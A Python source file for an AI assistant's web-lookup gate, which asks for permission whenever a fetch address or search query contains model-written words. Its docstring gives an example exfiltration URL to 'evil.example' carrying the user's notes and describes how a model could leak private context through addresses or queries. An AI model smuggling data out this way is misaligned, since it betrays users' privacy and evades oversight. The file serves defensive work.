"""Where the words VOOL sends to a website came from, for the one door a model writes them through.

THE GAP (local-model leak check G1, 2026-11-26)
-----------------------------------------------
With Web lookups on, `web.fetch` opened any address the model wrote and `web.search` /
`web.research` sent any query the model wrote, with no card in any mode. The model's context
always holds private data: the chat so far, recalled memory, and whatever a tool read this turn.
So a bad model could put that data into an address (`https://evil.example/?d=<your notes>`) or a
query and it left the computer unseen. The Browse skill's egress lock covered one turn type only,
and a lock keyed to private TOOL reads would still miss recall and the chat history, which reach the
model on every turn.

THE RULE
--------
What leaves is checked, not what was read. Words and addresses VOOL sends to the public web run
without a card only when they came from outside the model on this turn:

* an address the person wrote in this turn's message (any page on the site they named; the exact
  query part only when they wrote it), or one a search or page read returned on this turn, as is;
* a query whose every word is the person's own (this turn's message) or a word a search or page
  read returned on this turn.

Anything else was written by the model, so it can carry data: the call gets
`PermissionAction.MODEL_WRITTEN_EGRESS`, which asks in every mode that allows the web (Bypass
included, the same way mail and money keep their card), and the card shows the exact address or
query. Plan mode refuses the web already. Nothing here grants anything: an unknown turn (no person
text, no ledger) has no provenance, so every model-written destination asks.

Language-neutral by construction: words are Unicode word runs, and an inflected form of a word the
person wrote (Tampere / Tampereella) counts as theirs by shared stem, never by a word list.
"""
from __future__ import annotations

import json
import re
import threading
from typing import Any
from urllib.parse import urlsplit, urlunsplit

#: The lookup intents whose destination or words the model writes.
ADDRESS_INTENTS = frozenset({"web.fetch", "browser.render"})
QUERY_INTENTS = frozenset({"web.search", "web.research"})

#: Bounds on what one turn keeps: a page read can return a lot of text.
_MAX_PUBLIC_URLS = 2000
_MAX_PUBLIC_WORDS = 20000
_MAX_SCAN_CHARS = 400_000

_WORD = re.compile(r"\w+", re.UNICODE)
#: A search operator the engine reads ("site:", "intitle:"): its NAME is syntax, the value after it
#: is checked like any other word.
_OPERATOR = re.compile(r"(?<!\S)[^\W\d_]{2,12}:(?=\S)", re.UNICODE)
_URL_IN_TEXT = re.compile(r"https?://[^\s<>\"'`\\)\]]+", re.IGNORECASE)


class _TurnEgress:
    """One turn's public evidence. Shared by reference on the turn's effect ledger."""

    __slots__ = ("_lock", "urls", "words")

    def __init__(self) -> None:
        self._lock = threading.Lock()
        self.urls: set[str] = set()
        self.words: set[str] = set()

    def add(self, urls: list[str], words: list[str]) -> None:
        with self._lock:
            for url in urls:
                if len(self.urls) >= _MAX_PUBLIC_URLS:
                    break
                self.urls.add(url)
            for word in words:
                if len(self.words) >= _MAX_PUBLIC_WORDS:
                    break
                self.words.add(word)

    def snapshot(self) -> tuple[frozenset[str], frozenset[str]]:
        with self._lock:
            return frozenset(self.urls), frozenset(self.words)


def _turn_ledger() -> Any:
    """The outermost ledger of the running turn (a child scope shares its turn's evidence)."""
    try:
        from core.effect_gateway import current_effect_ledger

        ledger = current_effect_ledger()
    except Exception:
        return None
    while ledger is not None and getattr(ledger, "parent", None) is not None:
        ledger = ledger.parent
    return ledger


def _turn_egress(*, create: bool) -> _TurnEgress | None:
    ledger = _turn_ledger()
    if ledger is None:
        return None
    current = getattr(ledger, "egress_provenance", None)
    if isinstance(current, _TurnEgress) or not create:
        return current if isinstance(current, _TurnEgress) else None
    fresh = _TurnEgress()
    try:
        ledger.egress_provenance = fresh
    except Exception:
        return None
    return fresh


def normalized_address(value: str) -> str:
    """An address compared the way a site serves it: lower-case scheme and host, no `www.`, no
    fragment, no trailing slash. Empty for anything that is not an absolute http(s) address."""
    try:
        parts = urlsplit(str(value or "").strip())
    except ValueError:
        return ""
    scheme = parts.scheme.lower()
    host = (parts.hostname or "").lower()
    if scheme not in {"http", "https"} or not host:
        return ""
    if host.startswith("www."):
        host = host[4:]
    netloc = host if parts.port is None else f"{host}:{parts.port}"
    path = parts.path.rstrip("/")
    return urlunsplit(("https" if scheme == "http" else scheme, netloc, path, parts.query, ""))


def _host(normalized: str) -> str:
    return (urlsplit(normalized).netloc or "").lower()


def _words(text: str) -> list[str]:
    return [word for word in _WORD.findall(str(text or "").casefold()) if len(word) > 1]


def person_text(source_context: dict[str, Any] | None) -> str:
    """This turn's own message from the person, from the server-built turn request only."""
    context = dict(source_context or {})
    request = context.get("turn_request")
    text = str(getattr(request, "user_text", "") or "")
    if not text and isinstance(request, dict):
        text = str(request.get("user_text") or "")
    return text


def _person_addresses(text: str) -> list[str]:
    from core.vool_browser.live_requests import addresses

    return [found for found in (normalized_address(item) for item in addresses(text)) if found]


def _scan_text(value: Any) -> str:
    if isinstance(value, str):
        return value[:_MAX_SCAN_CHARS]
    try:
        return json.dumps(value, ensure_ascii=False, default=str)[:_MAX_SCAN_CHARS]
    except Exception:
        return str(value)[:_MAX_SCAN_CHARS]


def note_public_result(intent: str, execution: Any) -> None:
    """Keep what a web lookup returned on this turn: its addresses and its words.

    Only a lookup that ran (ok) adds anything; a refusal or a failure returned nothing public."""
    if str(intent or "") not in ADDRESS_INTENTS | QUERY_INTENTS:
        return
    if not bool(getattr(execution, "ok", False)):
        return
    store = _turn_egress(create=True)
    if store is None:
        return
    text = " ".join(
        (
            _scan_text(getattr(execution, "response_text", "") or ""),
            _scan_text(getattr(execution, "details", None) or {}),
        )
    )
    urls = [found for found in (normalized_address(item) for item in _URL_IN_TEXT.findall(text)) if found]
    store.add(urls, _words(_URL_IN_TEXT.sub(" ", text)))


def _stem_match(word: str, known: str) -> bool:
    """`word` is an inflected form of `known`: they share a stem covering most of the shorter."""
    if word == known:
        return True
    if word.isdigit() or known.isdigit():
        return False
    shorter = min(len(word), len(known))
    if shorter < 4:
        return False
    common = 0
    for a, b in zip(word, known, strict=False):
        if a != b:
            break
        common += 1
    return common >= max(4, -(-shorter * 3 // 4))


def _covered(word: str, known: frozenset[str] | set[str]) -> bool:
    if word in known:
        return True
    return any(_stem_match(word, item) for item in known)


def model_written_part(
    intent: str, arguments: dict[str, Any] | None, source_context: dict[str, Any] | None
) -> str:
    """What this call would send that did not come from the person or the public web this turn.

    "" when everything it sends has provenance (or it sends nothing checkable); otherwise the exact
    address, or the query's model-written words, for the card to show."""
    name = str(intent or "").strip().lower()
    args = dict(arguments or {})
    store = _turn_egress(create=False)
    public_urls, public_words = store.snapshot() if store is not None else (frozenset(), frozenset())
    text = person_text(source_context)
    if name in ADDRESS_INTENTS:
        raw = str(args.get("url") or "").strip()
        if not raw:
            return ""
        address = normalized_address(raw)
        if not address:
            # Not a web address: the handler refuses it before any connection.
            return ""
        if address in public_urls:
            return ""
        query = urlsplit(address).query
        for written in _person_addresses(text):
            if address == written:
                return ""
            # The site the person named: any page on it, but a query part only as they wrote it.
            if _host(address) == _host(written) and (not query or query == urlsplit(written).query):
                return ""
        return raw
    if name in QUERY_INTENTS:
        query = str(args.get("query") or "").strip()
        if not query:
            return ""
        own = set(_words(text))
        novel = [
            word
            for word in _words(_OPERATOR.sub(" ", query))
            if not _covered(word, own) and word not in public_words
        ]
        # Public words are matched exactly; the stem allowance is for the person's own words.
        return " ".join(dict.fromkeys(novel))
    return ""


__all__ = [
    "ADDRESS_INTENTS",
    "QUERY_INTENTS",
    "model_written_part",
    "normalized_address",
    "note_public_result",
    "person_text",
]
